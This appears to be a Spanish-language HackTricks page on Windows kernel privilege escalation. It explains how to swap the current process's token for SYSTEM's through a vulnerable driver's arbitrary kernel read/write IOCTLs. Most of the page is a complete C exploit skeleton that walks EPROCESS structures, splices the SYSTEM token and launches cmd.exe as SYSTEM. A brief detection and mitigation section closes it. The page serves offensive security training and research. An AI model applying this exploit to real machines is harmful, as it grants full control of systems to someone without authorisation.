# <span class="translation-source-anchor" id="windows-kernel-eop-token-stealing-with-arbitrary-kernel-rw"></span>Escalada de privilegios en el kernel de Windows: robo de tokens con lectura/escritura arbitraria en el kernel

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Descripción general

Si un controlador vulnerable expone un IOCTL que proporciona al atacante primitivas de lectura o escritura arbitrarias en el kernel, a menudo se pueden obtener privilegios de NT AUTHORITY\SYSTEM robando un token de acceso de SYSTEM. La técnica copia el puntero Token del EPROCESS de un proceso SYSTEM al EPROCESS del proceso actual.<sup>[[2]](#references)</sup>

Por qué funciona:
- Cada proceso tiene una estructura EPROCESS que contiene, entre otros campos, un Token (en realidad, un EX_FAST_REF a un objeto token).
- El proceso SYSTEM (PID 4) tiene un token con todos los privilegios habilitados.
- Al reemplazar EPROCESS.Token del proceso actual por el puntero al token de SYSTEM, el proceso actual pasa a ejecutarse inmediatamente como SYSTEM.<sup>[[1]](#references)</sup>

> Los desplazamientos de EPROCESS varían según la versión de Windows. Determínalos dinámicamente (mediante símbolos) o usa constantes específicas de cada versión. Recuerda también que EPROCESS.Token es un EX_FAST_REF (los 3 bits inferiores son indicadores del recuento de referencias).

## <span class="translation-source-anchor" id="high-level-steps"></span>Pasos generales

1) Localiza la base de ntoskrnl.exe y resuelve la dirección de PsInitialSystemProcess.
   - Desde el modo de usuario, usa NtQuerySystemInformation(SystemModuleInformation) o EnumDeviceDrivers para obtener las bases de los controladores cargados.
   - Suma el desplazamiento de PsInitialSystemProcess (obtenido de símbolos o mediante ingeniería inversa) a la base del kernel para obtener su dirección.
2) Lee el puntero en PsInitialSystemProcess → es un puntero del kernel al EPROCESS de SYSTEM.
3) Desde el EPROCESS de SYSTEM, lee los desplazamientos de UniqueProcessId y ActiveProcessLinks para recorrer la lista doblemente enlazada de estructuras EPROCESS (ActiveProcessLinks.Flink/Blink) hasta encontrar el EPROCESS cuyo UniqueProcessId sea igual a GetCurrentProcessId(). Guarda ambos:
   - EPROCESS_SYSTEM (para SYSTEM)
   - EPROCESS_SELF (para el proceso actual)
4) Lee el valor del token de SYSTEM: Token_SYS = *(EPROCESS_SYSTEM + TokenOffset).
   - Enmascara los 3 bits inferiores: Token_SYS_masked = Token_SYS & ~0xF (normalmente ~0xF o ~0x7, según la compilación; en x64 se usan los 3 bits inferiores: máscara 0xFFFFFFFFFFFFFFF8).
5) Opción A (habitual): conserva los 3 bits inferiores de tu token actual y añádelos al puntero de SYSTEM para mantener coherente el recuento de referencias integrado.
   - Token_YO = *(EPROCESS_SELF + TokenOffset)
   - Token_NEW = (Token_SYS_masked | (Token_ME & 0x7))
6) Escribe Token_NEW de nuevo en (EPROCESS_SELF + TokenOffset) usando tu primitiva de escritura en el kernel.
7) Tu proceso actual ahora se ejecuta como SYSTEM. Si quieres, inicia un nuevo cmd.exe o powershell.exe para confirmarlo.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="pseudocode"></span>Pseudocódigo

A continuación se muestra un esqueleto que solo utiliza dos IOCTL de un controlador vulnerable: uno para leer 8 bytes del kernel y otro para escribir 8 bytes en el kernel. Sustitúyelos por la interfaz de tu controlador.<sup>[[1]](#references)</sup>

```c
#include <Windows.h>
#include <Psapi.h>
#include <stdint.h>

// Device + IOCTLs are driver-specific
#define DEV_PATH   "\\\\.\\VulnDrv"
#define IOCTL_KREAD  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_KWRITE CTL_CODE(FILE_DEVICE_UNKNOWN, 0x802, METHOD_BUFFERED, FILE_ANY_ACCESS)

// Version-specific (examples only – resolve per build!)
static const uint32_t Off_EPROCESS_UniquePid    = 0x448; // varies
static const uint32_t Off_EPROCESS_Token        = 0x4b8; // varies
static const uint32_t Off_EPROCESS_ActiveLinks  = 0x448 + 0x8; // often UniquePid+8, varies

BOOL kread_qword(HANDLE h, uint64_t kaddr, uint64_t *out) {
    struct { uint64_t addr; } in; struct { uint64_t val; } outb; DWORD ret;
    in.addr = kaddr; return DeviceIoControl(h, IOCTL_KREAD, &in, sizeof(in), &outb, sizeof(outb), &ret, NULL) && (*out = outb.val, TRUE);
}
BOOL kwrite_qword(HANDLE h, uint64_t kaddr, uint64_t val) {
    struct { uint64_t addr, val; } in; DWORD ret;
    in.addr = kaddr; in.val = val; return DeviceIoControl(h, IOCTL_KWRITE, &in, sizeof(in), NULL, 0, &ret, NULL);
}

// Get ntoskrnl base (one option)
uint64_t get_nt_base(void) {
    LPVOID drivers[1024]; DWORD cbNeeded;
    if (EnumDeviceDrivers(drivers, sizeof(drivers), &cbNeeded) && cbNeeded >= sizeof(LPVOID)) {
        return (uint64_t)drivers[0]; // first is typically ntoskrnl
    }
    return 0;
}

int main(void) {
    HANDLE h = CreateFileA(DEV_PATH, GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) return 1;

    // 1) Resolve PsInitialSystemProcess
    uint64_t nt = get_nt_base();
    uint64_t PsInitialSystemProcess = nt + /*offset of symbol*/ 0xDEADBEEF; // resolve per build

    // 2) Read SYSTEM EPROCESS
    uint64_t EPROC_SYS; kread_qword(h, PsInitialSystemProcess, &EPROC_SYS);

    // 3) Walk ActiveProcessLinks to find current EPROCESS
    DWORD myPid = GetCurrentProcessId();
    uint64_t cur = EPROC_SYS; // list is circular
    uint64_t EPROC_ME = 0;
    do {
        uint64_t pid; kread_qword(h, cur + Off_EPROCESS_UniquePid, &pid);
        if ((DWORD)pid == myPid) { EPROC_ME = cur; break; }
        uint64_t flink; kread_qword(h, cur + Off_EPROCESS_ActiveLinks, &flink);
        cur = flink - Off_EPROCESS_ActiveLinks; // CONTAINING_RECORD
    } while (cur != EPROC_SYS);

    // 4) Read tokens
    uint64_t tok_sys, tok_me;
    kread_qword(h, EPROC_SYS + Off_EPROCESS_Token, &tok_sys);
    kread_qword(h, EPROC_ME  + Off_EPROCESS_Token, &tok_me);

    // 5) Mask EX_FAST_REF low bits and splice refcount bits
    uint64_t tok_sys_mask = tok_sys & ~0xF; // or ~0x7 on some builds
    uint64_t tok_new = tok_sys_mask | (tok_me & 0x7);

    // 6) Write back
    kwrite_qword(h, EPROC_ME + Off_EPROCESS_Token, tok_new);

    // 7) We are SYSTEM now
    system("cmd.exe");
    return 0;
}
```

Notes:
- Desplazamientos: usa `dt nt!_EPROCESS` de WinDbg con los archivos PDB del objetivo, o un cargador de símbolos en tiempo de ejecución, para obtener los desplazamientos correctos. No los codifiques a ciegas.
- Máscara: en x64, el token es un EX_FAST_REF; los 3 bits inferiores son bits del contador de referencias. Conservar los bits inferiores originales del token evita inconsistencias inmediatas en el contador de referencias.
- Estabilidad: es preferible elevar los privilegios del proceso actual; si elevas los de un proceso auxiliar de corta duración, podrías perder SYSTEM cuando se cierre.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="detection--mitigation"></span>Detección y mitigación
- La causa principal es cargar controladores de terceros sin firmar o que no son de confianza y que exponen IOCTL potentes.
- La lista de bloqueo de controladores del kernel (HVCI/CI), DeviceGuard y las reglas de reducción de la superficie de ataque pueden impedir que se carguen controladores vulnerables.
- Las soluciones EDR pueden detectar secuencias sospechosas de IOCTL que implementan lecturas y escrituras arbitrarias, así como intercambios de tokens.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [HTB Reaper: filtración mediante una cadena de formato + desbordamiento de búfer en la pila → ROP de VirtualAlloc (RCE) y robo de token del kernel](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [2] [FuzzySecurity: desarrollo de exploits para el kernel de Windows (ejemplos de robo de tokens)](https://www.fuzzysecurity.com/tutorials/expDev/17.html)

{{#include ../../banners/hacktricks-training.md}}
